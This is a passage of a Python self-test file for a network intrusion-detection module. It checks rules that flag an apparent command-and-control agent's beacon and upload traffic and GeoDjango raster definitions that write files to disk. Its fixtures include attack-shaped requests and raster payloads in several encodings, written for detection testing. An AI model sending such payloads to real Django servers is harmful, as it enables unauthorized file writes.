T6_SESS = b"SESSID=DESKTOP-APS9SQ0-6326"
T6_Q = b"?_=171940781&cb=9192"
T6_REFERER = b"https://www.google.com/"
T6_ORIGIN = b"https://127.0.0.1"


def _t6_poll(target=b"/v1/status" + T6_Q, cookie=T6_SESS,
             referer=T6_REFERER):
    h = b"GET " + target + b" HTTP/1.1\r\nHost: v\r\n"
    if cookie is not None:
        h += b"Cookie: " + cookie + b"\r\n"
    if referer is not None:
        h += b"Referer: " + referer + b"\r\n"
    return h + b"\r\n"


def _t6_result(target=b"/upload", cookie=T6_SESS, origin=T6_ORIGIN,
               ctype=b"application/json", body=b'{"session":"s","data":"x"}'):
    h = b"POST " + target + b" HTTP/1.1\r\nHost: v\r\n"
    if cookie is not None:
        h += b"Cookie: " + cookie + b"\r\n"
    if origin is not None:
        h += b"Origin: " + origin + b"\r\n"
    if ctype is not None:
        h += b"Content-Type: " + ctype + b"\r\n"
    h += b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
    return h + body


def _t6_fire(raw, flow=None, src="10.0.0.9", dst="10.0.0.2", now=1.0,
             cfg=None, port=80):
    w = hw.HttpWatch(cfg=cfg) if cfg is not None else hw.HttpWatch()
    return _tt_codes(w.feed(flow or ("t6" + str(abs(hash(raw)))),
                            src, dst, port, raw, True, now=now))


def _t6_out(raw, flow=None, src="10.0.0.9", cfg=None):
    w = hw.HttpWatch(cfg=cfg) if cfg is not None else hw.HttpWatch()
    return [f for f in w.feed(flow or ("t6o" + str(abs(hash(raw)))), src,
                              "10.0.0.2", 80, raw, True, now=1.0)
            if f.code == "HTTP-136"]


def _t6_h2(method, path, extra, peer=("198.51.100.7", "203.0.113.7", 80)):
    """Drive a real HEADERS frame, as the h2c call site does."""
    st = hw.H2ConnectionState("t6h2", synced=True, peer=peer)
    pairs = [(b":method", method), (b":path", path), (b":scheme", b"http"),
             (b":authority", b"oktos.lab")] + list(extra)
    blk = b"".join(_hpack_literal(n, v) for n, v in pairs)
    return [f.code for f in st.feed(
        [hw.H2Frame(len(blk), hw.FRAME_HEADERS, hw.FLAG_END_HEADERS, 1, blk)],
        from_client=True, now=1.0) if f.code in hw.TOOL_MARKER_CODES]


def test_t06_constants():
    check("T06: four poll paths", len(hw.OKTOS_POLL_PATHS) == 4)
    check("T06: three result paths", len(hw.OKTOS_RESULT_PATHS) == 3)
    check("T06: the two path sets are disjoint",
          not (hw.OKTOS_POLL_PATHS & hw.OKTOS_RESULT_PATHS))
    check("T06: the cookie name", hw.OKTOS_COOKIE_NAME == b"SESSID")
    check("T06: the poll Referer", hw.OKTOS_POLL_REFERER == T6_REFERER)
    check("T06: the result Origin", hw.OKTOS_RESULT_ORIGIN == T6_ORIGIN)
    check("T06: the result media type",
          hw.OKTOS_RESULT_CTYPE == b"application/json")
    # The 12-digit ceiling is the whole false-positive defence against
    # jQuery's own 13-digit epoch cache-buster.
    check("T06: '_' accepts 12 digits",
          hw.OKTOS_QUERY_RE.fullmatch(b"_=123456789012&cb=abcd") is not None)
    check("T06: '_' refuses 13 digits",
          hw.OKTOS_QUERY_RE.fullmatch(b"_=1234567890123&cb=abcd") is None)
    check("T06: '_' accepts one digit",
          hw.OKTOS_QUERY_RE.fullmatch(b"_=1&cb=abcd") is not None)
    check("T06: the hostname may hold dots",
          hw.OKTOS_SESS_RE.fullmatch(b"web01.example.net-0042") is not None)
    check("T06: the id needs exactly four trailing digits",
          hw.OKTOS_SESS_RE.fullmatch(b"HOST-123") is None
          and hw.OKTOS_SESS_RE.fullmatch(b"HOST-12345") is None)


def test_t06_poll_stage():
    for p in sorted(hw.OKTOS_POLL_PATHS):
        check(f"T06 poll: {p.decode()} fires",
              _t6_fire(_t6_poll(target=p + T6_Q)) == ["HTTP-136"])
    # The captured line, byte for byte.
    check("T06 poll: the captured request fires",
          _t6_fire(_t6_poll(
              target=b"/jquery-3.3.1.min.js?_=171940781&cb=9192"))
          == ["HTTP-136"])
    # '_' is uptime in milliseconds, so every width up to the ceiling fires.
    for n in (1, 5, 9, 10, 11, 12):
        q = b"?_=" + b"1" * n + b"&cb=9192"
        check(f"T06 poll: '_' with {n} digits fires",
              _t6_fire(_t6_poll(target=b"/v1/status" + q)) == ["HTTP-136"])
    check("T06 poll: a dotted hostname fires",
          _t6_fire(_t6_poll(cookie=b"SESSID=web01.example.net-0042"))
          == ["HTTP-136"])


def test_t06_result_stage():
    for p in sorted(hw.OKTOS_RESULT_PATHS):
        check(f"T06 result: {p.decode()} fires",
              _t6_fire(_t6_result(target=p)) == ["HTTP-136"])
    check("T06 result: the captured upload fires",
          _t6_fire(_t6_result(target=b"/submit.php")) == ["HTTP-136"])
    # RFC 9110 8.3 lets a media-type carry parameters.
    check("T06 result: a charset parameter is still application/json",
          _t6_fire(_t6_result(ctype=b"application/json; charset=utf-8"))
          == ["HTTP-136"])
    check("T06 result: the media type compares case-insensitively",
          _t6_fire(_t6_result(ctype=b"Application/JSON")) == ["HTTP-136"])


def test_t06_evidence():
    f = _t6_out(_t6_poll(target=b"/favicon.ico" + T6_Q))
    check("T06 evidence: one finding", len(f) == 1)
    ev = f[0].evidence
    check("T06 evidence: names the tool", ev["tool"] == "Oktos")
    check("T06 evidence: the stage is poll", ev["stage"] == "poll")
    check("T06 evidence: the path", ev["path"] == "/favicon.ico")
    check("T06 evidence: the hostname to isolate",
          ev["agent_hostname"] == "DESKTOP-APS9SQ0")
    check("T06 evidence: critical", f[0].severity == hw.CRITICAL)
    check("T06 evidence: the release was not run",
          "release not run" in ev["source_repo"])
    check("T06 evidence: the body is never logged",
          not any("body" in k for k in ev))
    g = _t6_out(_t6_result(target=b"/v1/data"))
    check("T06 evidence: the result stage is recorded",
          len(g) == 1 and g[0].evidence["stage"] == "result")
    check("T06 evidence: the hostname comes from the cookie on both stages",
          g and g[0].evidence["agent_hostname"] == "DESKTOP-APS9SQ0")
    check("T06 evidence: the editable-marker caveat rides along",
          "a quiet sensor is never proof of absence" in g[0].evidence["note"])


def test_t06_method_is_a_condition():
    # Each stage belongs to its own method. Without the method check the two
    # would blur into one looser rule, which is the bite mutation.
    check("T06 method: GET to a result path is silent",
          _t6_fire(b"GET /upload HTTP/1.1\r\nHost: v\r\nCookie: " + T6_SESS
                   + b"\r\nOrigin: " + T6_ORIGIN
                   + b"\r\nContent-Type: application/json\r\n\r\n") == [])
    check("T06 method: POST to a poll path is silent",
          _t6_fire(b"POST /v1/status" + T6_Q + b" HTTP/1.1\r\nHost: v\r\n"
                   b"Cookie: " + T6_SESS + b"\r\nReferer: " + T6_REFERER
                   + b"\r\nContent-Length: 0\r\n\r\n") == [])
    for m in (b"HEAD", b"PUT", b"DELETE", b"OPTIONS"):
        check(f"T06 method: {m.decode()} on a poll path is silent",
              _t6_fire(m + b" /v1/status" + T6_Q + b" HTTP/1.1\r\nHost: v\r\n"
                       b"Cookie: " + T6_SESS + b"\r\nReferer: "
                       + T6_REFERER + b"\r\nContent-Length: 0\r\n\r\n") == [])
        # The same method against a RESULT path with every result-stage field
        # present. This is the case that separates "the method is a
        # condition" from "the method is a hint": drop the method check and
        # each of these fires.
        for rp in sorted(hw.OKTOS_RESULT_PATHS):
            check(f"T06 method: {m.decode()} on {rp.decode()} with full "
                  f"result fields is silent",
                  _t6_fire(m + b" " + rp + b" HTTP/1.1\r\nHost: v\r\n"
                           b"Cookie: " + T6_SESS + b"\r\nOrigin: "
                           + T6_ORIGIN + b"\r\nContent-Type: "
                           b"application/json\r\nContent-Length: 0"
                           b"\r\n\r\n") == [])


def test_t06_negatives():
    # jQuery's own cache-buster: a 13-digit epoch in milliseconds.
    check("T06 negative: 13-digit '_' as jQuery sends is silent",
          _t6_fire(_t6_poll(
              target=b"/jquery-3.3.1.min.js?_=1719407810000&cb=9192")) == [])
    for q, why in ((b"?_=171940781", "missing cb"),
                   (b"?_=171940781&cb=9192&x=1", "an extra parameter"),
                   (b"?cb=9192&_=171940781", "the two swapped"),
                   (b"?_=171940781&cb=ABCD", "an uppercase cb"),
                   (b"?_=171940781&cb=919", "a three-character cb"),
                   (b"?_=&cb=9192", "an empty '_'"),
                   (b"", "no query at all")):
        check(f"T06 negative: {why} is silent",
              _t6_fire(_t6_poll(target=b"/v1/status" + q)) == [])
    for ck, why in ((b"SESSID=a1b2c3d4e5f67890", "an ordinary random token"),
                    (b"SESSID=DESKTOP-APS9SQ0-6326; theme=dark",
                     "a second cookie beside SESSID"),
                    (b"theme=dark; SESSID=DESKTOP-APS9SQ0-6326",
                     "a second cookie before SESSID"),
                    (b"PHPSESSID=DESKTOP-APS9SQ0-6326", "PHPSESSID"),
                    (b"sessid=DESKTOP-APS9SQ0-6326",
                     "a lowercase cookie name (RFC 6265 is case-sensitive)"),
                    (None, "no cookie at all")):
        check(f"T06 negative: {why} is silent",
              _t6_fire(_t6_poll(cookie=ck)) == [])
    check("T06 negative: a Google Referer with a query is silent",
          _t6_fire(_t6_poll(
              referer=b"https://www.google.com/search?q=a")) == [])
    check("T06 negative: no Referer is silent",
          _t6_fire(_t6_poll(referer=None)) == [])
    # Cobalt Strike ships the same jQuery profile path. Without the agent's
    # query and lone cookie it is not this rule's business.
    check("T06 negative: Cobalt Strike's jquery profile path is silent",
          _t6_fire(b"GET /jquery-3.3.1.min.js HTTP/1.1\r\nHost: v\r\n"
                   b"Referer: " + T6_REFERER + b"\r\n\r\n") == [])
    # Result-stage lookalikes.
    check("T06 negative: a JSON POST with the site's own Origin is silent",
          _t6_fire(_t6_result(origin=b"https://shop.example.com")) == [])
    check("T06 negative: a local dev server on :3000 is silent",
          _t6_fire(_t6_result(origin=b"http://127.0.0.1:3000")) == [])
    check("T06 negative: http in place of https Origin is silent",
          _t6_fire(_t6_result(origin=b"http://127.0.0.1")) == [])
    check("T06 negative: a form POST is silent",
          _t6_fire(_t6_result(
              ctype=b"application/x-www-form-urlencoded")) == [])
    check("T06 negative: no Content-Type is silent",
          _t6_fire(_t6_result(ctype=None)) == [])
    check("T06 negative: no Origin is silent",
          _t6_fire(_t6_result(origin=None)) == [])
    check("T06 negative: a query on the result stage is silent",
          _t6_fire(_t6_result(target=b"/upload?x=1")) == [])
    check("T06 negative: an unlisted path is silent",
          _t6_fire(_t6_poll(target=b"/v1/health" + T6_Q)) == []
          and _t6_fire(_t6_result(target=b"/api/upload")) == [])
    # The marker values in a body are not this rule's carrier.
    body = b'{"path":"/v1/status","cookie":"SESSID=DESKTOP-APS9SQ0-6326"}'
    check("T06 negative: the fields quoted in a body are silent",
          _t6_fire(b"POST /api/log HTTP/1.1\r\nHost: v\r\nContent-Type: "
                   b"application/json\r\nContent-Length: "
                   + str(len(body)).encode() + b"\r\n\r\n" + body) == [])


def test_t06_over_h2c():
    poll = [(b"cookie", T6_SESS), (b"referer", T6_REFERER)]
    check("T06 h2c: the poll fires over h2c",
          _t6_h2(b"GET", b"/v1/status" + T6_Q, poll) == ["HTTP-136"])
    res = [(b"cookie", T6_SESS), (b"origin", T6_ORIGIN),
           (b"content-type", b"application/json")]
    check("T06 h2c: the result fires over h2c",
          _t6_h2(b"POST", b"/upload", res) == ["HTTP-136"])
    # RFC 9113 8.2.3: a cookie list may arrive split across header fields.
    # Pooling the pairs is what makes "exactly one cookie" mean one cookie.
    split_one = [(b"cookie", b"SESSID=DESKTOP-APS9"),
                 (b"cookie", b"SQ0-6326"), (b"referer", T6_REFERER)]
    check("T06 h2c: a split cookie is not counted as two",
          _t6_h2(b"GET", b"/v1/status" + T6_Q, split_one) == [])
    split_two = [(b"cookie", T6_SESS), (b"cookie", b"theme=dark"),
                 (b"referer", T6_REFERER)]
    check("T06 h2c: two cookies in two fields are seen as two",
          _t6_h2(b"GET", b"/v1/status" + T6_Q, split_two) == [])
    check("T06 h2c: the method comes from :method, so GET/POST still split",
          _t6_h2(b"GET", b"/upload", res) == []
          and _t6_h2(b"POST", b"/v1/status" + T6_Q, poll) == [])


def test_t06_latch_and_allowlist():
    w = hw.HttpWatch()
    req = _t6_poll()
    a = w.feed("k1", "10.0.0.9", "10.0.0.2", 80, req, True, now=1.0)
    b = w.feed("k2", "10.0.0.9", "10.0.0.2", 80, req, True, now=2.0)
    check("T06 latch: the first fires", _tt_codes(a) == ["HTTP-136"])
    check("T06 latch: the second is held down", _tt_codes(b) == [])
    c = w.feed("k3", "10.0.0.7", "10.0.0.2", 80, req, True, now=3.0)
    check("T06 latch: a different source is its own key",
          _tt_codes(c) == ["HTTP-136"])
    cfg = hw.WatchConfig(tool_marker_allow_src=frozenset({"10.0.0.9"}))
    f = _t6_out(req, cfg=cfg, flow="kallow")
    check("T06 allowlist: still reported", len(f) == 1)
    check("T06 allowlist: dropped to info",
          f and f[0].severity == hw.INFO
          and f[0].evidence.get("allowlisted_source") is True)


def test_t06_survives_segmentation():
    for raw, where in ((_t6_poll(), "poll"), (_t6_result(), "result")):
        for mss in (512, 64, 17, 4, 1):
            w = hw.HttpWatch()
            got = []
            for i in range(0, len(raw), mss):
                got += _tt_codes(w.feed(
                    f"t6seg{mss}{where}", "10.0.0.9", "10.0.0.2", 80,
                    raw[i:i + mss], True, now=1.0))
            check(f"T06 mss {mss}: the {where} stage still fires",
                  got == ["HTTP-136"])


def test_t06_both_families():
    # The rule reads only parsed HTTP, so both families must agree. The
    # parity tier proves this across every fixture; this is the floor.
    for raw, name in ((_t6_poll(), "poll"), (_t6_result(), "result")):
        v4 = _t6_fire(raw, flow="f4" + name, src="10.0.0.9")
        v6 = _t6_fire(raw, flow="f6" + name, src="2001:db8::9")
        check(f"T06 v6: the {name} stage fires over IPv6", v6 == ["HTTP-136"])
        check(f"T06 v6: identical verdict on both families", v4 == v6)


# ---------------------------------------------------------------------------
# HTTP-113: GeoDjango raster definition sent to disk (Django4Shell)
# ---------------------------------------------------------------------------

_H113_DEF = ('{"driver":"GTiff","name":"/tmp/lab/x.tif",'
             '"width":1,"height":1,"srid":4326}')


def _h113_q(value, name="r__contains", safe=""):
    import urllib.parse
    return ("GET /f?" + name + "=" + urllib.parse.quote(value, safe=safe)
            + " HTTP/1.1\r\nHost: v\r\n\r\n").encode()


def _h113_form(value, name="raster", safe=""):
    import urllib.parse
    body = (name + "=" + urllib.parse.quote(value, safe=safe)).encode()
    return ((f"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: "
             f"application/x-www-form-urlencoded\r\nContent-Length: "
             f"{len(body)}\r\n\r\n").encode() + body)


def _h113_json(raw_body):
    b = raw_body.encode() if isinstance(raw_body, str) else raw_body
    return ((f"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: "
             f"application/json\r\nContent-Length: {len(b)}\r\n\r\n")
            .encode() + b)


def _h113_multipart(content, filename=None, pname="raster",
                    charset=None, boundary="BB"):
    disp = f'Content-Disposition: form-data; name="{pname}"'
    if filename:
        disp += f'; filename="{filename}"'
    hdrs = disp.encode()
    if charset:
        hdrs += f"\r\nContent-Type: text/plain; charset={charset}".encode()
    elif filename:
        hdrs += b"\r\nContent-Type: application/json"
    raw = content if isinstance(content, bytes) else content.encode()
    body = (b"--" + boundary.encode() + b"\r\n" + hdrs + b"\r\n\r\n"
            + raw + b"\r\n--" + boundary.encode() + b"--\r\n")
    return ((f"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: "
             f"multipart/form-data; boundary={boundary}\r\nContent-Length: "
             f"{len(body)}\r\n\r\n").encode() + body)


def _h113(raw, src="10.0.0.9", dst="10.0.0.2", port=80, cfg=None, w=None):
    an = w or (hw.HttpWatch(cfg=cfg) if cfg is not None else hw.HttpWatch())
    out = an.feed(f"h113{len(raw)}{raw[:24]!r}", src, dst, port, raw,
                  True, now=1.0)
    return [f for f in out if f.code == "HTTP-113"]


def test_h113_positives():
    for label, raw, carrier in (
            ("plain urlencoded definition", _h113_form(_H113_DEF),
             "body_urlencoded"),
            ("fully percent-encoded", _h113_form(_H113_DEF, safe=""),
             "body_urlencoded"),
            ("u-escaped driver key",
             _h113_form(_H113_DEF.replace('"driver"', r'"driver"')),
             "body_urlencoded"),
            ("duplicate driver, last is GTiff",
             _h113_form('{"driver":"MEM","driver":"GTiff","name":"/t/x",'
                        '"width":1,"height":1,"srid":4326}'),
             "body_urlencoded"),
            ("numeric driver (an index)",
             _h113_form('{"driver":1,"name":"/t/x","width":1,"height":1,'
                        '"srid":4326}'), "body_urlencoded"),
            ("multipart text part", _h113_multipart(_H113_DEF),
             "multipart_text"),
            ("JSON body, definition as a string value",
             _h113_json('{"raster":' + hw.json.dumps(_H113_DEF) + '}'),
             "json_string"),
            ("JSON body, definition as a nested object",
             _h113_json('{"a":{"b":{"raster":' + _H113_DEF + '}}}'),
             "json_object"),
            ("query-string lookup (the 15307 carrier)",
             _h113_q(_H113_DEF), "query"),
            ("trailing whitespace passes both steps",
             _h113_form(_H113_DEF + "   "), "body_urlencoded"),
            ("embedded newline (Django's regex is DOTALL)",
             _h113_form('{\n"driver":"GTiff",\n"name":"/t/x","width":1,'
                        '"height":1,"srid":4326}'), "body_urlencoded"),
            ("NaN is accepted by json.loads",
             _h113_form('{"driver":"GTiff","name":"/t/x","width":NaN,'
                        '"height":1,"srid":4326}'), "body_urlencoded"),
    ):
        got = _h113(raw)
        check(f"HTTP-113 fires: {label}", len(got) == 1)
        if got:
            check(f"HTTP-113 carrier is {carrier}: {label}",
                  got[0].evidence["carrier"] == carrier)

    # bool driver: measured, and not in the preflight's list. Python makes
    # bool a subclass of int, so Django reaches get_driver(1).
    got = _h113(_h113_form('{"driver":true,"name":"/t/x","width":1,'
                           '"height":1,"srid":4326}'))
    check("HTTP-113 fires on a bool driver, which Django reads as index 1",
          len(got) == 1
          and got[0].evidence["driver_resolved_by"] == "index(bool)")


def test_h113_severity_split():
    got = _h113(_h113_form(_H113_DEF))
    check("HTTP-113 critical when name is a real disk path",
          got and got[0].severity == hw.CRITICAL
          and got[0].evidence["target_on_disk"] is True)
    got = _h113(_h113_form('{"driver":"GTiff","name":"/vsimem/x",'
                           '"width":1,"height":1,"srid":4326}'))
    check("HTTP-113 high when name is under /vsimem/",
          got and got[0].severity == hw.HIGH
          and got[0].evidence["target_on_disk"] is False)
    # A name that merely CONTAINS /vsimem/ is not under it.
    got = _h113(_h113_form('{"driver":"GTiff","name":"/tmp/vsimem/x",'
                           '"width":1,"height":1,"srid":4326}'))
    check("HTTP-113 critical when /vsimem/ is not the prefix",
          got and got[0].severity == hw.CRITICAL)
    # A non-string name is not under /vsimem/ either.
    got = _h113(_h113_form('{"driver":"GTiff","name":5,"width":1,'
                           '"height":1,"srid":4326}'))
    check("HTTP-113 critical when name is not even a string",
          got and got[0].severity == hw.CRITICAL)


def test_h113_negatives():
    for label, raw in (
            ("driver is MEM",
             _h113_form('{"driver":"MEM","name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("driver is mem, lowercase",
             _h113_form('{"driver":"mem","name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("driver is Mem, mixed case",
             _h113_form('{"driver":"Mem","name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("duplicate driver, last is MEM",
             _h113_form('{"driver":"GTiff","driver":"MEM","name":"/t/x",'
                        '"width":1,"height":1,"srid":4326}')),
            ("no driver at all (Django defaults to MEM)",
             _h113_form('{"name":"/t/x","width":1,"height":1,'
                        '"srid":4326}')),
            ("no name",
             _h113_form('{"driver":"GTiff","width":1,"height":1,'
                        '"srid":4326}')),
            ("no srid",
             _h113_form('{"driver":"GTiff","name":"/t/x","width":1,'
                        '"height":1}')),
            ("no width",
             _h113_form('{"driver":"GTiff","name":"/t/x","height":1,'
                        '"srid":4326}')),
            ("no height",
             _h113_form('{"driver":"GTiff","name":"/t/x","width":1,'
                        '"srid":4326}')),
            ("leading non-breaking space (regex yes, json.loads no)",
             _h113_form(" " + _H113_DEF)),
            ("trailing junk (fails Django's regex)",
             _h113_form(_H113_DEF + "junk")),
            ("leading BOM (a BOM is not \\s, so the regex fails)",
             _h113_form("﻿" + _H113_DEF)),
            ("null driver (Django raises on Driver(None))",
             _h113_form('{"driver":null,"name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("list driver (Django raises)",
             _h113_form('{"driver":["GTiff"],"name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("float driver (not an int, so Django raises)",
             _h113_form('{"driver":1.5,"name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("dict driver (Django raises)",
             _h113_form('{"driver":{"a":1},"name":"/t/x","width":1,'
                        '"height":1,"srid":4326}')),
            ("the same definition in a multipart FILE part",
             _h113_multipart(_H113_DEF, filename="r.json")),
            ("an ordinary business object",
             _h113_form('{"name":"report","driver":"bob"}')),
            ("a GeoJSON geometry posted to a geometry field",
             _h113_form('{"type":"Point","coordinates":[1,2]}',
                        name="geom")),
            ("an empty JSON object", _h113_form("{}")),
            ("not JSON at all", _h113_form("hello world")),
            ("a JSON array, not an object",
             _h113_form('[{"driver":"GTiff","name":"/t/x","width":1,'
                        '"height":1,"srid":4326}]')),
    ):
        check(f"HTTP-113 silent: {label}", _h113(raw) == [])


def test_h113_body_cap():
    # Django refuses a body over DATA_UPLOAD_MAX_MEMORY_SIZE before reading
    # it, so a larger body is not this attack. Decided on the DECLARED
    # length, which still holds when a tap truncated the body.
    check("HTTP-113 cap is Django's DATA_UPLOAD_MAX_MEMORY_SIZE",
          hw.DJANGO_DATA_UPLOAD_MAX == 2621440
          and hw.WATCH_DEFAULTS.django_raster_max_body == 2621440)
    import urllib.parse
    pad = "A" * 2700000
    big = ('{"driver":"GTiff","name":"/t/x","width":1,"height":1,'
           '"srid":4326,"pad":"' + pad + '"}')
    body = ("raster=" + urllib.parse.quote(big, safe="")).encode()
    raw = ((f"POST /f HTTP/1.1\r\nHost: v\r\nContent-Type: "
            f"application/x-www-form-urlencoded\r\nContent-Length: "
            f"{len(body)}\r\n\r\n").encode() + body)
    w = hw.HttpWatch()
    out = [f for f in w.feed("cap", "10.0.0.9", "10.0.0.2", 80, raw, True,
                             now=1.0) if f.code == "HTTP-113"]
    check("HTTP-113 silent past the cap", out == [])
    check("HTTP-113 counts the over-cap request",
          w.stats.get("django_raster_body_over_cap") == 1)
    # Padding the bands data cannot push a live definition past the cap.
    small = ('{"driver":"GTiff","name":"/t/x","width":1,"height":1,'
             '"srid":4326,"pad":"' + "A" * 1000 + '"}')
    check("HTTP-113 still fires just under the cap",
          len(_h113(_h113_form(small))) == 1)
    # Two ceilings, and they are different things. Raising only the Django
    # cap does NOT make a 2.7 MiB body visible, because cfg.body_cap (1 MiB
    # by default) is what decides how much body this module ever decoded.
    # Measured: the request stops being counted as over-cap, and the rule is
    # still silent - but now it records that it was blinded.
    cfg = hw.replace(hw.WATCH_DEFAULTS, django_raster_max_body=8 << 20)
    w2 = hw.HttpWatch(cfg=cfg)
    out = [f for f in w2.feed("cap2", "10.0.0.9", "10.0.0.2", 80, raw,
                              True, now=1.0) if f.code == "HTTP-113"]
    check("HTTP-113 silent past body_cap even with the Django cap raised",
          out == [])
    check("HTTP-113 records that truncation blinded it, so silence is not "
          "read as absence",
          w2.stats.get("django_raster_body_truncated") == 1)
    check("HTTP-113 no longer counts it as over the Django cap",
          not w2.stats.get("django_raster_body_over_cap"))
    # Raising BOTH ceilings is what actually closes the gap.
    cfg2 = hw.replace(hw.WATCH_DEFAULTS, django_raster_max_body=8 << 20,
                      body_cap=4 << 20)
    w3 = hw.HttpWatch(cfg=cfg2)
    out = [f for f in w3.feed("cap3", "10.0.0.9", "10.0.0.2", 80, raw,
                              True, now=1.0) if f.code == "HTTP-113"]
    check("HTTP-113 fires once body_cap is raised with the Django cap",
          len(out) == 1)


def test_h113_querydict_parity():
    # Django's QueryDict uses parse_qsl with the DEFAULT separator, which is
    # '&' alone: ';' is not a separator, so a ';' inside a value stays in
    # the value. Splitting on ';' the way a tolerant server would, as the
    # module's other walkers do, would cut this definition in half.
    semi = ('{"driver":"GTiff","name":"/t/a;b","width":1,"height":1,'
            '"srid":4326}')
    got = _h113(_h113_form(semi, safe=""))
    check("HTTP-113 reads a ';' inside a value, as QueryDict does",
          len(got) == 1 and got[0].evidence["name"] == "/t/a;b")
    pairs = hw.django_query_values(b"a=1;b=2")
    check("django_query_values: ';' is not a separator",
          pairs == [("a", "1;b=2")])
    pairs = hw.django_query_values(b"a=1&b=2")
    check("django_query_values: '&' is the separator",
          pairs == [("a", "1"), ("b", "2")])
    check("django_query_values: blank values are kept",
          hw.django_query_values(b"a=") == [("a", "")])
    # '+' is a space and %HH decodes, per parse_qsl.
    check("django_query_values: '+' decodes to a space",
          hw.django_query_values(b"a=x+y") == [("a", "x y")])
    # Undecodable bytes are replaced, not dropped.
    vals = hw.django_query_values(b"a=%ff%fe")
    check("django_query_values: undecodable octets are replaced",
          vals and vals[0][1] and "�" in vals[0][1])


def test_h113_evidence_discipline():
    got = _h113(_h113_form(_H113_DEF))
    check("HTTP-113 fires once for the evidence check", len(got) == 1)
    if not got:
        return
    ev = got[0].evidence
    check("HTTP-113 names the five keys it matched",
          ev["keys_present"] == list(hw.DJANGO_RASTER_KEYS))
    check("HTTP-113 reports the target path, which is the finding",
          ev["name"] == "/tmp/lab/x.tif")
    check("HTTP-113 reports how the driver resolved",
          ev["driver_resolved_by"] == "name" and ev["driver"] == "GTiff")
    check("HTTP-113 names both CVEs' paths in the verdict",
          "CVE-2026-124827" in ev["likely_path"])
    check("HTTP-113 quotes Django's own check as the grounds",
          "init_raster" in ev["django_check"])
    # The pixel payload is never read and never logged.
    big_bands = ('{"driver":"GTiff","name":"/t/x","width":1,"height":1,'
                 '"srid":4326,"bands":[{"data":[9,9,9],'
                 '"nodata_value":"SECRETPIXELS"}]}')
    got = _h113(_h113_form(big_bands))
    check("HTTP-113 never logs the bands payload",
          got and "SECRETPIXELS" not in str(got[0].evidence))
    # The fingerprint is annotation, never a gate.
    raw = _h113_form(_H113_DEF).replace(
        b"Host: v\r\n", b"Host: v\r\nCookie: csrftoken=a; sessionid=b\r\n")
    got = _h113(raw)
    check("HTTP-113 annotates a Django fingerprint when present",
          got and got[0].evidence.get("django_fingerprint")
          == ["csrftoken_cookie", "sessionid_cookie"])
    check("HTTP-113 fires without any fingerprint: arming is by grammar",
          _h113(_h113_form(_H113_DEF))
          and "django_fingerprint" not in _h113(
              _h113_form(_H113_DEF))[0].evidence)


def test_h113_h2c_query_carrier():
    # The spatial-lookup carrier rides the request-target, which HPACK has
    # already decoded, so it works over h2c. The BODY carriers do not:
    # h2c DATA frames reach no general body sink, the same stated gap that
    # holds for every other Tier F rule.
    import urllib.parse
    path = ("/f?r__contains="
            + urllib.parse.quote(_H113_DEF, safe="")).encode()
    blk = (_hpack_literal(b":method", b"GET")
           + _hpack_literal(b":scheme", b"http")
           + _hpack_literal(b":path", path)
           + _hpack_literal(b":authority", b"v"))
    w = hw.HttpWatch()
    w.feed("h2", "10.0.0.9", "10.0.0.2", 8080, hw.H2_PREFACE, True, now=1.0)
    out = w.feed("h2", "10.0.0.9", "10.0.0.2", 8080,
                 _h2_frame_bytes(hw.FRAME_SETTINGS, 0, 0, b"")
                 + _h2_frame_bytes(hw.FRAME_HEADERS, hw.FLAG_END_HEADERS,
                                   1, blk), True, now=1.0)
    got = [f for f in out if f.code == "HTTP-113"]
    check("HTTP-113 fires over h2c on the query carrier", len(got) == 1)
    check("HTTP-113 over h2c names the lookup path",
          got and "15307" in got[0].evidence["likely_path"])


def test_h113_registry():
    d = hw.FINDING_REGISTRY["HTTP-113"]
    check("HTTP-113 tier F", d.tier == "F")
    check("HTTP-113 base severity high (critical is the escalation)",
          d.severity == hw.HIGH)
    check("HTTP-113 confidence exact", d.confidence == hw.EXACT)
    check("HTTP-113 covers both CVEs",
          d.cves == ("CVE-2026-124827", "CVE-2026-15307"))
    for cve, score in (("CVE-2026-124827", 8.8), ("CVE-2026-15307", 8.8)):
        e = hw.CVE_CATALOG[cve]
        check(f"{cve} pinned at {score}", e["score"] == score)
        check(f"{cve} vector pinned",
              e["vector"] == "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H")
        check(f"{cve} CWE-73", e["cwe"] == "CWE-73")
        check(f"{cve} not in KEV", e["kev"] is False)


def main():
    for fn in sorted([v for k, v in globals().items() if k.startswith("test_")],
                     key=lambda f: f.__code__.co_firstlineno):
        fn()
    print(f"\n{PASS}/{PASS + FAIL} self-test checks passed")
    if FAILURES:
        print("\nfailures:")
        for f in FAILURES:
            print("  " + f)
    return 1 if FAIL else 0




# ---------------------------------------------------------------------------
# Drupal tier (HTTP-114..119). Arming needs a response that proves the host
# is installed Drupal; the request rules then fire for that host. Each helper
# feeds request-then-response or a single request, as the carrier needs.
# ---------------------------------------------------------------------------
_DHOST = b"drupal.example"


def _d_arm(w, host=_DHOST, major=11, installed=True, server="10.0.0.2",
           port=80, now=1000.0):
    """Arm a host as installed Drupal through a real response shape."""
    req = b"GET / HTTP/1.1\r\nHost: " + host + b"\r\n\r\n"
    w.feed("arm" + host.decode(), "10.0.0.9", server, port, req, True, now=now)
    hdr = b"HTTP/1.1 200 OK\r\n"
    if major is not None:
        hdr += b"X-Generator: Drupal %d (https://www.drupal.org)\r\n" % major
    if installed:
        hdr += b"X-Drupal-Cache: HIT\r\nX-Drupal-Dynamic-Cache: MISS\r\n"
    hdr += b"Content-Length: 0\r\n\r\n"
    w.feed("arm" + host.decode(), "10.0.0.9", server, port, hdr, False, now=now)


def _d_req(w, target, host=_DHOST, body=b"", ctype=None, cookie=None,
           fid=None, server="10.0.0.2", port=80, now=1001.0, method=b"GET"):
    h = method + b" " + target + b" HTTP/1.1\r\nHost: " + host + b"\r\n"
    if cookie is not None:
        h += b"Cookie: " + cookie + b"\r\n"
    if ctype is not None:
